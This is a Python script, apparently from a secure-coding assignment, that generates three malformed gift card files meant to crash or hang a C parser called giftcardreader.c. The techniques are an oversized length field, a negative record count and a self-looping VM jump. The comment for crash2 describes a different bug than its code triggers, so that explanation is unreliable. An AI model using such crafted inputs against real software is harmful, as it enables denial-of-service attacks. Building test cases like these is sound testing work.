import struct

def card_bytes(records, merchant=b"GiftCardz.com", customer=b"B" * 32):
    """
    Build ONE complete gift card exactly in the format giftcardreader.c expects.

    File layout:

      [4 bytes: num_bytes]
      [num_bytes bytes of card data]

    Card data layout:

      merchant_id (32 bytes)
      customer_id (32 bytes)
      num_records (4 bytes)
      record1
      record2
      ...

    Each record layout:

      record_size (4 bytes)
      record_type (4 bytes)
      payload
    """

    # Start with merchant and customer fields (both fixed 32 bytes)
    data = merchant.ljust(32, b" ")[:32]
    data += customer.ljust(32, b" ")[:32]

    # Number of records in this card
    data += struct.pack("<I", len(records))

    # Append each record
    for rtype, payload in records:

        # record_size includes the 8-byte header + payload
        rec = struct.pack("<I", 8 + len(payload))
        rec += struct.pack("<I", rtype)
        rec += payload

        data += rec

    # Prepend the total length field (num_bytes)
    return struct.pack("<I", len(data)) + data


# ============================================================
# crash1.gft
# ============================================================
#
# Bug exploited:
#   The program trusts the length field (num_bytes) and blindly mallocs
#   that much memory without checking if the file actually contains that data.
#
# Attack idea:
#   Write a normal gift card first, then a second "fake" card that claims
#   a huge size (0xFFFFFFFF) but provides no content.
#
# This causes invalid memory allocation / pointer usage and crashes.
#

def make_crash1(path):

    # A harmless first card (type 2 = message record with null terminator)
    card1 = [(2, b"ok\x00")]

    # Build the first valid card
    b1 = card_bytes(card1, merchant=b"CARD1", customer=b"C" * 32)

    # Second card: only write the length field, claiming ~4GB of data
    # (but no actual card content follows)
    b2 = struct.pack("<I", 0xFFFFFFFF)

    with open(path, "wb") as f:
        f.write(b1)
        f.write(b2)


# ============================================================
# crash2.gft
# ============================================================
#
# Bug exploited (different root cause from crash1):
#   The animation VM trusts its program counter and only bounds-checks
#   against the upper end of the 256-byte program buffer. A negative jump
#   (opcode 0x09 with a signed arg1) can push `pc` before the buffer, and the
#   next iteration will fetch opcodes from that invalid address, crashing at
#   the switch statement in animate().
#
# Attack idea:
#   Provide a well-formed animated record, but make the very first
#   instruction a large negative jump. On the second interpreter iteration,
#   `pc` points before the allocated program buffer; the fetch of `op`/`arg1`/
#   `arg2` dereferences an invalid pointer and segfaults inside the switch.
#

def make_crash2(path):
    data = b""

    # merchant_id (32 bytes)
    data += b"CRASH2".ljust(32, b"\x00")

    # customer_id (32 bytes)
    data += b"A" * 32

    # number_of_gift_card_records = -66 (intentional negative to trigger bug)
    data += struct.pack("<i", -66)

    # prepend num_bytes
    blob = struct.pack("<I", len(data)) + data

    with open(path, "wb") as f:
        f.write(blob)


# ============================================================
# hang.gft
# ============================================================
#
# Bug exploited:
#   In the animation VM:
#
#     opcode 0x09 does: pc += (char)arg1
#     then the loop always adds: pc += 3
#
#   If arg1 = -3 (0xFD), then:
#
#     pc += -3
#     pc += 3
#     ----------------
#     net change = 0
#
#   This causes the program counter to never move → infinite loop.
#
# Attack idea:
#   Build an animation program that jumps -3 forever.
#   Again use length misreport to bypass the feof loop bug.
#

def make_hang(path):

    # First harmless card
    card1 = [(2, b"ok\x00")]

    # 32-byte message field
    msg = b"LOOP".ljust(32, b"Z")

    # Program that loops forever
    prog = bytearray(256)
    prog[0:3] = bytes([0x09, 0xFD, 0x00])  # jump back -3 bytes

    payload = msg + bytes(prog)
    card2 = [(3, payload)]

    b1 = card_bytes(card1, merchant=b"CARD1", customer=b"C" * 32)

    # Build second card normally
    real = card_bytes(card2, merchant=b"CARD2", customer=b"D" * 32)

    # Lie about its length so fread stops early
    inflate = 32
    declared = (len(real) - 4) + inflate

    # Replace the true length with the fake one
    b2 = struct.pack("<I", declared) + real[4:]

    with open(path, "wb") as f:
        f.write(b1)
        f.write(b2)


# ============================================================
# Generate all malicious test cases
# ============================================================

if __name__ == "__main__":
    make_crash1("testcases/invalid/crash1.gft")
    make_crash2("testcases/invalid/crash2.gft")
    make_hang("testcases/invalid/hang.gft")
